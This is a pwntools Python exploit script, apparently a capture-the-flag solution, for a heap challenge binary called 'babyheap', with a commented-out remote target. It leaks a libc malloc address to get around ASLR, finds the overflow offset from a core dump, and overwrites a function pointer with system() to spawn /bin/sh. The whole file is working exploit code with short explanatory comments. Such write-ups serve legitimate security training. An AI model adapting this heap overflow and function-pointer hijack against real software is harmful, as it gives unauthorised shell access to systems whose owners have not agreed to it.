from pwn import *
# set this to your preferred terminal
context.terminal=['foot']

# with aslr on, we need a leak to find system()
# luckily, they made it easy
def get_malloc_leak(p):
    # truly the scourge of a generation
    p.sendlineafter('talk', '6767')
    p.readuntil('\n')
    leak = p.readuntil('\n')[:-1].decode('utf-8')
    print('malloc:', leak)
    return int(leak, 16)
# we have a heap bof
# how many characters do we need to overwrite the speak function pointer?
# this function finds out
def overflow_offset():
    pt = process('./babyheap')
    pl = b'/bin/sh\x00' + cyclic(60)
    make_cat(pt, pl)
    cat_talk(pt,'0')
    pt.wait()
    core = pt.corefile
    # rax since we are calling a function pointer
    # and that is where they are called from
    assert p64(core.rax) in pl
    return cyclic_find(core.rax)
def make_cat(p, name):
    p.sendlineafter('talk', '2')
    p.sendlineafter(':', name)
def cat_talk(p, index):
    p.sendlineafter('talk', '3')
    p.sendlineafter(':', index)

# heap buffer overflow into talk function pointer
# find overflow offset
overflow = overflow_offset()
p = process('./babyheap')
# for remote solve
#p = remote('challs.nusgreyhats.org', 31367)
libc_malloc = get_malloc_leak(p)
# o = system - malloc
# o + malloc = system
# spin up the binary once in gdb to find the difference between system and malloc
# p system
# p malloc
# these addresses will change due to aslr, but it doesn't matter
# the offset remains the same
offset = 0x7ffff785e570 - 0x7ffff78bdb50
libc_system = libc_malloc + offset
print('system: ', hex(libc_system))
make_cat(p, b'/bin/sh\x00' + b'A'*overflow + p64(libc_system))
#gdb.attach(p, gdbscript='''''') # uncomment for a gdb session to open before the final crash
cat_talk(p, '0')

p.interactive()
